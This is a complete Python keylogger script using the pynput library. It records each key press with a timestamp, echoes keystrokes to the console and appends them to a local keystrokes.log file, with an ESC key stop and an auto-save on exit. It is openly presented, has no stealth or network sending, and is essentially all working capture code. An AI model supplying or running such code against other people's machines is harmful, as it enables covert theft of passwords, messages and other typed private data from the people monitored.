import logging
import datetime
from pynput import keyboard
import os
import sys
import atexit

class KeyLogger:
    def __init__(self, log_file="keystrokes.log"):
        """
        Initialize the keylogger
        
        Args:
            log_file (str): Path to the log file where keystrokes will be saved
        """
        self.log_file = log_file
        self.keystrokes_buffer = []  # Buffer to store keystrokes
        self.setup_logging()
        self.listener = None
        
        # Register cleanup function to run on exit
        atexit.register(self.save_on_exit)
        
    def setup_logging(self):
        """Setup logging configuration"""
        logging.basicConfig(
            filename=self.log_file,
            level=logging.DEBUG,
            format='%(asctime)s - %(message)s',
            datefmt='%Y-%m-%d %H:%M:%S'
        )
        
    def on_press(self, key):
        """
        Callback function called when a key is pressed
        
        Args:
            key: The key that was pressed
        """
        try:
            current_time = datetime.datetime.now().strftime("%H:%M:%S")
            
            # Handle special keys
            if hasattr(key, 'char') and key.char is not None:
                # Regular character key
                keystroke_info = f"[{current_time}] '{key.char}'"
                self.keystrokes_buffer.append(keystroke_info)
                print(f"🔤 {keystroke_info}")
            else:
                # Special key (like space, enter, etc.)
                key_name = str(key).replace("Key.", "")
                keystroke_info = f"[{current_time}] <{key_name}>"
                self.keystrokes_buffer.append(keystroke_info)
                print(f"⌨️  {keystroke_info}")
                
        except AttributeError:
            # Handle other special cases
            keystroke_info = f"[{current_time}] {key}"
            self.keystrokes_buffer.append(keystroke_info)
            print(f"🔧 {keystroke_info}")
    
    def on_release(self, key):
        """
        Callback function called when a key is released
        
        Args:
            key: The key that was released
        """
        # Stop the keylogger if ESC key is pressed
        if key == keyboard.Key.esc:
            print("\n🛑 ESC key pressed. Stopping keylogger...")
            print("💾 Saving keystrokes to file...")
            self.save_keystrokes_to_file()
            return False
    
    def save_keystrokes_to_file(self):
        """Save all keystrokes from buffer to file"""
        try:
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(f"\n=== Session started at {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')} ===\n")
                for keystroke in self.keystrokes_buffer:
                    f.write(keystroke + "\n")
                f.write(f"=== Session ended at {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')} ===\n\n")
            print(f"✅ Keystrokes saved to: {self.log_file}")
        except Exception as e:
            print(f"❌ Error saving keystrokes: {e}")
    
    def save_on_exit(self):
        """Function called automatically when program exits"""
        if self.keystrokes_buffer:
            print("\n💾 Auto-saving keystrokes on exit...")
            self.save_keystrokes_to_file()
    
    def start_logging(self):
        """Start the keylogger"""
        print("🚀 Keylogger started! Press ESC to stop.")
        print(f"📁 Keystrokes will be saved to: {self.log_file}")
        print("⌨️  Start typing to see keystrokes in real-time...")
        print("-" * 60)
        
        # Start listening for keyboard events
        with keyboard.Listener(
            on_press=self.on_press,
            on_release=self.on_release
        ) as listener:
            self.listener = listener
            listener.join()
    
    def stop_logging(self):
        """Stop the keylogger"""
        if self.listener:
            self.listener.stop()

def main():
    """Main function to run the keylogger"""
    print("🎯 Simple Keylogger")
    print("=" * 60)
    
    # Create keylogger instance
    keylogger = KeyLogger()
    
    try:
        # Start logging
        keylogger.start_logging()
    except KeyboardInterrupt:
        print("\n🛑 Keylogger interrupted by user (Ctrl+C)")
        keylogger.stop_logging()
    except Exception as e:
        print(f"❌ An error occurred: {e}")
    finally:
        print("🏁 Keylogger stopped.")

if __name__ == "__main__":
    main()
